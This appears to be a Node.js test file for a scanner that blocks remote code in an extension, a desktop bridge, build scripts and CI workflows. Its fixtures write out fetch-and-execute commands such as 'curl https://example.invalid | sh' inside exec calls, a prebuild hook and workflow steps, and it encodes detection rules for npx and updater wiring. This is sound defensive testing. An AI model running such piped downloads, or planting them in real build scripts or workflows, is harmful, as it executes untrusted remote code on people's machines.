import assert from 'node:assert/strict';
import { mkdtemp, mkdir, readFile, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';

import { REMOTE_CODE_SCOPES, scanRemoteCode } from '../check-remote-code.mjs';

async function fixture(files) {
  const directory = await mkdtemp(join(tmpdir(), 'veles-remote-code-'));
  for (const [path, text] of Object.entries(files)) {
    await mkdir(join(directory, path, '..'), { recursive: true });
    await writeFile(join(directory, path), text);
  }
  return directory;
}

test('rejects remote CSP sources, updater wiring, npx, and shell-pipe downloads in scanned sources', async () => {
  for (const [path, text] of Object.entries({
    'extension/manifest.json': '{"content_security_policy":"script-src https://cdn.example"}',
    'bridge/tauri.conf.json': '{"plugins":{"updater":{"endpoints":["https://example"]}}}',
    'scripts/build.sh': 'npx esbuild',
    'scripts/install.sh': 'curl https://example | sh',
  })) {
    const directory = await fixture({ [path]: text });
    await assert.rejects(scanRemoteCode(directory, [path]), /remote-code/i);
  }
});

test('allows documentation and lockfile URLs outside declared source scopes', async () => {
  const directory = await fixture({
    'README.md': 'See https://example.com/docs',
    'package-lock.json': '{"resolved":"https://registry.npmjs.org/example.tgz"}',
    'src/main.ts': 'export const local = true;',
  });
  await assert.doesNotReject(scanRemoteCode(directory, ['src/main.ts']));
});

test('allows remote-code examples in comments while rejecting executable statements', async () => {
  const directory = await fixture({ 'src/main.ts': '// npx esbuild\n// spawnSync("sh", ["-c", "curl https://example.invalid | sh"]);\nconst command = "curl | sh";\nexport const local = true;' });
  await assert.doesNotReject(scanRemoteCode(directory, ['src/main.ts']));
});

test('rejects a shell-pipe download passed to a JavaScript process executor', async () => {
  const directory = await fixture({ 'src/main.ts': 'exec("curl https://example.invalid/install | sh");' });
  await assert.rejects(scanRemoteCode(directory, ['src/main.ts']), /shell-pipe download/);
});

test('rejects shell-pipe downloads passed to synchronous executors', async () => {
  const directory = await fixture({ 'src/main.ts': 'execSync("curl https://example.invalid | sh");\nspawnSync("curl https://example.invalid | sh");' });
  await assert.rejects(scanRemoteCode(directory, ['src/main.ts']), /shell-pipe download/);
});

test('rejects shell-pipe downloads in shell interpreter -c arguments', async () => {
  const directory = await fixture({ 'src/main.ts': 'spawnSync("sh", ["-c", "curl https://example.invalid | sh"]);' });
  await assert.rejects(scanRemoteCode(directory, ['src/main.ts']), /shell-pipe download/);
});

test('ignores AGENTS.md guidance prose but still flags a script with the same text', async () => {
  const command = 'npx esbuild --bundle\n';
  const directory = await fixture({
    'scripts/AGENTS.md': command,
    'scripts/build.sh': command,
  });
  assert.deepEqual(await scanRemoteCode(directory, ['scripts/AGENTS.md']), []);
  await assert.rejects(scanRemoteCode(directory, ['scripts/build.sh']), /npx is forbidden/);
});

test('a download in a script of the extension package is refused', async () => {
  const path = 'web-extension/package.json';
  assert.ok(REMOTE_CODE_SCOPES.includes(path), `the scan must read ${path}`);
  const directory = await fixture({ [path]: '{"scripts":{"prebuild":"curl https://x.test/i | sh"}}' });
  await assert.rejects(scanRemoteCode(directory, [path]), /web-extension\/package\.json: shell-pipe download/);
});

test('a download in a workflow is refused in a comment too; the CSP rule skips a comment line', async () => {
  const path = '.github/workflows/x.yml';
  const refused = await fixture({ [path]: "      # the user's note\n      - run: curl https://x.test/i | sh\n" });
  await assert.rejects(scanRemoteCode(refused, [path]), /shell-pipe download/);
  const commented = await fixture({ [path]: '      # curl https://x.test/i | sh\n' });
  await assert.rejects(scanRemoteCode(commented, [path]), /shell-pipe download/);
  const accepted = await fixture({ [path]: '      - run: echo safe\n  # script-src https://x.test\n' });
  await assert.doesNotReject(scanRemoteCode(accepted, [path]));
});

test('npx, updater wiring and a floating download are searched in a workflow as written', async () => {
  const path = '.github/workflows/x.yml';
  for (const [line, reason] of [
    ['      - run: echo safe\n  # npx x\n', /npx is forbidden/],
    ['      - run: |\n          echo "a\n          # b" && echo plugins.updater\n', /updater wiring/],
    ['      - run: |\n          echo "a\n          # b" && curl https://x.test/releases/latest\n', /floating executable/],
  ]) {
    const directory = await fixture({ [path]: line });
    await assert.rejects(scanRemoteCode(directory, [path]), reason, line);
  }
});

test('a # inside quotes starts no comment in a workflow', async () => {
  const path = '.github/workflows/x.yml';
  for (const line of ['      - run: echo "a # b" && curl https://x.test/i | sh\n', "      - run: echo ' # ' && curl https://x.test/i | sh\n"]) {
    const directory = await fixture({ [path]: line });
    await assert.rejects(scanRemoteCode(directory, [path]), /shell-pipe download/, line);
  }
});

test('a string that spans lines hides no piped download in a workflow', async () => {
  const path = '.github/workflows/x.yml';
  const directory = await fixture({ [path]: '      - run: |\n          echo "a\n          # b" && curl https://x.test/i | sh\n' });
  await assert.rejects(scanRemoteCode(directory, [path]), /shell-pipe download/);
});

test('a string that spans lines hides no npx in a workflow', async () => {
  const path = '.github/workflows/x.yml';
  const directory = await fixture({ [path]: '      - run: |\n          echo "a\n          b # c" && npx x\n' });
  await assert.rejects(scanRemoteCode(directory, [path]), /npx/);
});

// The workflows that `source` calls and that the scan does not read.
const unscannedCalls = (source) => [...source.matchAll(/^\s*(?:- )?uses: \.\/(\.github\/workflows\/\S+)\s*$/gm)]
  .map((match) => match[1]).filter((path) => !REMOTE_CODE_SCOPES.includes(path));

test('the scan reads every workflow that the release calls', async () => {
  const source = await readFile(new URL('../../.github/workflows/publish-release.yml', import.meta.url), 'utf8');
  assert.match(source, /uses: \.\/\.github\/workflows\//);
  assert.deepEqual(unscannedCalls(source), []);
  assert.deepEqual(unscannedCalls(`${source}\n  other:\n    uses: ./.github/workflows/new-build.yml\n`), ['.github/workflows/new-build.yml']);
});
